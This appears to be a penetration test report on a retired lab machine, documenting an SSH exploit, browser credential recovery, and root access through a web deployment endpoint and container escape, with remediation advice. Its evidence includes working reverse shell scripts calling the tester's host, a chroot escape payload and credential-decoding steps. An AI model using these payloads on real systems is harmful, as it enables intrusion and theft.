# DoubleTake Penetration Test Report

## 1. Executive Summary

On 28 December 2026 a penetration test was carried out against the server at 10.129.248.123 (DoubleTake). The assessment found that an outside party could take full control of the server.

The tester first gained access to a restricted application environment through a flaw in the remote login service. Inside it, the tester found a saved password for a web account stored in a form that was trivial to reverse. The same sign-in details were accepted by the remote login service and the website. Using the web account, the tester uploaded a program through the site's deployment feature; the platform operating that feature was out of date, and the program ran with full administrator rights. Both the standard and administrator-only proof files were read.

Overall risk is Critical. The remote login service and the application platform must be updated without delay. Saved sign-in details should be removed, the affected password changed and not reused, the deployment feature restricted so users cannot place or execute their own programs, and the website's sign-in protected by encryption.

## 2. Scope and Methodology

- Target: 10.129.248.123 (DoubleTake), Linux, retired box
- Tester source address: 10.10.14.136
- Date tested: 28 December 2026
- Scope: single target host 10.129.248.123

The assessment began with service and version discovery using nmap. The exposed remote login service was then exploited to obtain a foothold in a Docker container. Credentials were recovered from the container, used to sign in to the SSH service and website, and privilege was escalated through the web deployment endpoint and Docker runtime.

[MISSING: scope exclusions, rules of engagement and authorisation details]

## 3. Findings Summary

| ID | Title | Severity | CVSS | Affected component |
|---|---|---|---|---|
| F-01 | Docker 29.5.0 privilege escalation (CVE-2026-41567) | Critical | 9.9 | Docker 29.5.0 runtime on 10.129.248.123 |
| F-02 | Deployment endpoint allows placement and execution of uploaded binaries | Critical | 9.9 | Web deployment endpoint `/deploy` on 10.129.248.123:80 |
| F-03 | OpenSSH 10.6 authentication vulnerability (CVE-2026-123158) | Critical | 9.8 | SSH service on 10.129.248.123:22 |
| F-04 | Recoverable credentials stored in Firefox `logins.json` | High | 8.8 | `/home/alpine/.mozilla/firefox/zentara.default/logins.json` in the container |
| F-05 | Basic authentication credentials sent over unencrypted HTTP | Medium | 5.9 | Web server 10.129.248.123:80 (Basic realm Zentara) |

## 4. Attack Chain

1. Service and version scanning identified SSH on 22/tcp (OpenSSH 10.6) and HTTP on 80/tcp (nginx 1.24.0) with Basic authentication for realm Zentara (F-05, F-03).
2. The tester exploited CVE-2026-123158 in OpenSSH 10.6 using a Paramiko script that authenticated as `alpine` with a 300-character password, opened a session and executed a reverse shell to 10.10.14.136:9001, gaining access to a Docker container (F-03).
3. The tester searched the container, found `/home/alpine/.mozilla/firefox/zentara.default/logins.json`, and decoded the saved Zentara login for `http://172.17.0.1`: username `bob` and password `[REDACTED]` (F-04).
4. The tester signed in to SSH and the website as `bob` using the recovered credentials, and read the user flag from `user.txt` (F-04).
5. Using the authenticated web access, the tester uploaded `plant.tar` containing `usr/bin/xz` to `/deploy` with `workspace=/`, then uploaded `trigger.tar.xz` to `/deploy` with `workspace=/workspace`; the previously uploaded binary executed (F-02).
6. The payload mounted proc, changed root to `/proc/1/root` and connected back to 10.10.14.136:4444. Combined with Docker 29.5.0 vulnerable to CVE-2026-41567, this gave root access; the root flag was read from `/root/root.txt` (F-01).

## 5. Findings

### F-01: Docker 29.5.0 privilege escalation (CVE-2026-41567)

- Severity: Critical, CVSS 3.1 9.9 (AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H)
- Affected component: Docker 29.5.0 on 10.129.248.123
- Description: The target runs Docker 29.5.0, which the notes identify as vulnerable to CVE-2026-41567. The tester compiled a static C payload that mounts proc, changes root to `/proc/1/root`, changes directory to `/` and executes an interactive bash reverse shell to 10.10.14.136:4444. The binary was delivered through the web deployment endpoint (F-02) and triggered by a subsequent deployment request. The tester gained root access and read `/root/root.txt`. [MISSING: command or tool output identifying Docker 29.5.0 and the vendor description of CVE-2026-41567]
- Evidence:

The notes record that Docker is running on version 29.5.0 and is vulnerable to CVE-2026-41567. The payload used was:

```
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>

int main(int argc, char *argv[]) {
        mount("proc", "/proc", "proc", 0, NULL);
        chroot("/proc/1/root");
        chdir("/");
        execl("/bin/bash", "bash", "-c",
              "bash -i >& /dev/tcp/10.10.14.136/4444 0>&1", NULL);
        return 1;
}
```

```
$ gcc -static -o xz xz.c
$ cp xz /pkg/usr/bin/xz
$ cd pkg && tar cf ../plant.tar usr/bin/xz && cd ..
$ curl -u bob:[REDACTED] -F 'archive=@plant.tar' -F 'workspace=/' http://10.129.248.123/deploy
$ echo x > t && tar cf - t | xz > trigger.tar.xz
$ nc -lvnp 4444
$ curl -u bob:[REDACTED] -F 'archive=@trigger.tar.xz' -F 'workspace=/workspace' http://10.129.248.123/deploy
$ cat /root/root.txt
```

The notes record "gained access to root" after the trigger request. [MISSING: recorded output of the root flag read]

- Impact: An authenticated web user who can deploy archives can escalate to root on the target, resulting in full control of the host and its data.
- Remediation: Upgrade Docker from 29.5.0 to a release that fixes CVE-2026-41567. Restrict the deployment function to trusted administrators, run containers with reduced privileges and without access to host namespaces, and monitor for unexpected binaries or processes spawned by deployments.

### F-02: Deployment endpoint allows placement and execution of uploaded binaries

- Severity: Critical, CVSS 3.1 9.9 (AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H)
- Affected component: Web deployment endpoint `/deploy` on 10.129.248.123:80 (nginx 1.24.0)
- Description: The `/deploy` endpoint accepts an uploaded archive together with a workspace value. Authenticated as `bob`, the tester uploaded `plant.tar` containing `usr/bin/xz` with `workspace=/`, and then uploaded `trigger.tar.xz` with `workspace=/workspace`. The second upload caused the previously supplied program to execute and provided a reverse shell to the tester. The endpoint accepts a root workspace path and permits uploaded executable content to be run by the deployment workflow. [MISSING: HTTP responses from the `/deploy` requests and the listener transcript]
- Evidence:

The notes record that the tester could not upload through the website because an API token had expired, so the uploads were sent directly with curl.

```
$ cp xz /pkg/usr/bin/xz
$ cd pkg && tar cf ../plant.tar usr/bin/xz && cd ..
$ curl -u bob:[REDACTED] -F 'archive=@plant.tar' -F 'workspace=/' http://10.129.248.123/deploy
$ echo x > t && tar cf - t | xz > trigger.tar.xz
$ curl -u bob:[REDACTED] -F 'archive=@trigger.tar.xz' -F 'workspace=/workspace' http://10.129.248.123/deploy
```

- Impact: Any holder of the ordinary `bob` web account can place executable content in the deployment environment and have it executed. Combined with F-01 this led to root access; on its own it gives command execution with the privileges of the deployment process.
- Remediation: Do not accept arbitrary workspace paths such as `/`; restrict deployments to fixed, isolated workspace directories. Validate archive contents and reject executable files or unexpected paths. Never run uploaded content with the deployment service's privileges; use a dedicated low-privileged account and container isolation.

### F-03: OpenSSH 10.6 authentication vulnerability (CVE-2026-123158)

- Severity: Critical, CVSS 3.1 9.8 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)
- Affected component: SSH service on 10.129.248.123:22, OpenSSH 10.6 (protocol 2.0)
- Description: The target exposes OpenSSH 10.6, which the notes identify as vulnerable to CVE-2026-123158. The tester used a Python Paramiko script that attempted password authentication as `alpine` with a 300-character password made of repeated `A` characters (`pw = "A" * 300`). On successful authentication the script opened a session and executed a reverse shell to 10.10.14.136:9001. The tester gained access to a Docker container under the `alpine` account. [MISSING: output from the authentication attempts and the vendor description of CVE-2026-123158]
- Evidence:

```
$ nmap 10.129.248.123 -sV -sC
PORT STATE SERVICE VERSION
22/tcp open ssh OpenSSH 10.6 (protocol 2.0)
80/tcp open http nginx 1.24.0 (Ubuntu)
|_http-server-header: nginx/1.24.0 (Ubuntu)
| http-auth:
| HTTP/1.1 401 UNAUTHORIZED\x0D
|_ Basic realm=Zentara
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

The notes state that SSH is running on version 10.6, which is vulnerable to CVE-2026-123158. The payload script was:

```
#!/usr/bin/env python3
import paramiko
import sys
import time

host = sys.argv[1]
lhost = sys.argv[2]
lport = int(sys.argv[3]) if len(sys.argv) > 3 else 9001
pw = "A" * 300
t = paramiko.Transport((host, 22))
t.start_client(timeout=10)

for i in range(1, 7):
        try:
                t.auth_password("alpine", pw)
                print(f"[+] attempt {i}: authenticated")
                break
        except paramiko.AuthenticationException:
                print(f"[-] attempt {i}: denied")

if not t.is_authenticated():
        print("[-] failed")
        sys.exit(1)
rev = f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f"
ch = t.open_session()
ch.exec_command(rev)
time.sleep(1)
t.close()
print("[+] sent")
```

```
$ nc -lvnp 9001
$ python3 payload1.py 10.129.248.123 10.10.14.136 9001
```

The notes record that the tester gained access to a Docker container.

- Impact: A remote party without valid credentials could obtain an interactive shell in a container as `alpine`, enabling credential theft and further compromise of the environment.
- Remediation: Update OpenSSH from 10.6 to a version that fixes CVE-2026-123158. Disable password authentication where possible, restrict access to port 22 to trusted networks, and alert on repeated authentication attempts or unusual session activity.

### F-04: Recoverable credentials stored in Firefox `logins.json`

- Severity: High, CVSS 3.1 8.8 (AV:L/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H)
- Affected component: `/home/alpine/.mozilla/firefox/zentara.default/logins.json` in the accessible Docker container; saved login for `http://172.17.0.1` (realm Zentara)
- Description: A Firefox profile in `alpine`'s home directory contains `logins.json`. The saved entry for the Zentara realm at `http://172.17.0.1` stores the username and password in `encryptedUsername` and `encryptedPassword` fields that were only base64-encoded. Decoding them with CyberChef yielded username `bob` and password `[REDACTED]`. The recovered credentials were accepted by both the SSH service and the website, so access to the `alpine` account exposes reusable credentials for another account and multiple services. [MISSING: commands and output for the SSH and website logins]
- Evidence:

```
$ find ~ -name logins.json
/home/alpine/.mozilla/firefox/zentara.default/logins.json

$ cat /home/alpine/.mozilla/firefox/zentara.default/logins.json
{"nextId":2,"logins":[{"id":1,"hostname":"http://172.17.0.1","httpRealm":"Zentara","formActionOrigin":null,"usernameField":"","passwordField":"","encryptedUsername":"Ym9i","encryptedPassword": "***","guid":"{a1b2c3d4-e5f6-7890-abcd-ef1234567890}","encType":0,"timeCreated":1730000000000,"timeLastUsed":1730900000000,"timePasswordChanged":1730000000000,"timesUsed":14}],"potentiallyVulnerablePasswords":[],"dismissedBreachAlertsByLoginGUID":{},"version":3}
```

The notes record that decrypting the username and password with CyberChef produced username `bob` and password `[REDACTED]`. The tester then logged in to SSH and the website. The website screenshot is at `/home/ChromeHearts/zentara.png`.

- Impact: Any party with read access to the container or the `alpine` account can recover valid credentials for `bob`. Because the same password was accepted by both SSH and the website, capture of this one secret provides lateral movement across services.
- Remediation: Remove the saved login from the container image and any deployed profile, change `bob`'s password, and use unique credentials for the website and SSH. Require a primary password on the browser profile and do not store shared or reusable credentials in browser password stores.

### F-05: Basic authentication credentials sent over unencrypted HTTP

- Severity: Medium, CVSS 3.1 5.9 (AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N)
- Affected component: Web server 10.129.248.123:80 (nginx 1.24.0), Basic realm Zentara
- Description: The web service is exposed on port 80 over HTTP and uses HTTP Basic authentication for the Zentara realm. The scan lists only HTTP on port 80; no HTTPS service is identified. The tester submitted `bob`'s credentials with `curl -u` to `http://10.129.248.123/deploy`, sending the credentials in an unencrypted HTTP request. A party able to observe the network path could recover the credentials, which also worked for SSH (F-04). [MISSING: confirmation of whether an HTTPS service exists on any port not covered by the reported scan]
- Evidence:

```
$ nmap 10.129.248.123 -sV -sC
PORT STATE SERVICE VERSION
80/tcp open http nginx 1.24.0 (Ubuntu)
|_http-server-header: nginx 1.24.0 (Ubuntu)
| http-auth:
| HTTP/1.1 401 UNAUTHORIZED\x0D
|_ Basic realm=Zentara
```

```
$ curl -u bob:[REDACTED] -F 'archive=@trigger.tar.xz' -F 'workspace=/workspace' http://10.129.248.123/deploy
```

- Impact: Credentials for `bob` can be intercepted by an attacker positioned on the network path, leading to unauthorised access to the website and SSH service.
- Remediation: Serve the website and `/deploy` only over HTTPS, redirect HTTP requests to HTTPS, and replace Basic authentication over cleartext with an authentication mechanism protected by TLS. Rotate `bob`'s password and avoid reusing it for SSH.

## 6. Appendix

### Open ports and services

| Port | State | Service | Version |
|---|---|---|---|
| 22/tcp | open | ssh | OpenSSH 10.6 (protocol 2.0) |
| 80/tcp | open | http | nginx 1.24.0 (Ubuntu) |

Additional service information: OS Linux; CPE `cpe:/o:linux:linux_kernel`; HTTP Basic realm `Zentara`. The HTTP site has no title.

### Tools used

nmap, Python 3 with Paramiko, netcat (`nc`), CyberChef, `gcc`, `tar`, `xz`, `curl`, `find`, `cat`.

### Cleanup performed

[MISSING: cleanup performed — the notes record no cleanup or removal of uploaded archives, binaries, listeners, or credentials]

### Screenshots and proof files

- `/home/ChromeHearts/nmap.png`
- `/home/ChromeHearts/zentara.png`
- User flag: recorded as being in `user.txt` [MISSING: recorded command/output for the user flag read]
- Root flag: read with `$ cat /root/root.txt` [MISSING: recorded output of the root flag read]
